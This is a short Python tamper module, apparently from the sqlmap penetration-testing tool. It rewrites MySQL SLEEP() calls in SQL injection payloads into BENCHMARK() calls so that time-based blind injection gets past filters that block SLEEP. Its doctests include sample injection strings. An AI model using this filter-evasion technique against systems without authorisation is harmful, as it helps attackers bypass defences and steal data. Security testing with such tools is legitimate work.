#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

def tamper(payload, **kwargs):
    """
    Replaces SLEEP(n) with BENCHMARK(n*1000000, MD5(1)) (MySQL)

    Requirement:
        * MySQL

    Notes:
        * Useful where SLEEP() is filtered but BENCHMARK passes: the
          benchmark cost makes the response slow, which time-based blind
          injection can still measure. The delay is approximate, not equal
          to n seconds.

    >>> tamper('1 AND SLEEP(5)')
    '1 AND BENCHMARK(5000000,MD5(1))'
    >>> tamper('1 AND SLEEP(0)')
    '1 AND BENCHMARK(1000000,MD5(1))'
    """

    retVal = payload

    if payload:
        retVal = re.sub(
            r"(?i)\bSLEEP\s*\(\s*(\d+)\s*\)",
            lambda match: "BENCHMARK(%s,MD5(1))" % (max(int(match.group(1)), 1) * 1000000),
            payload,
        )

    return retVal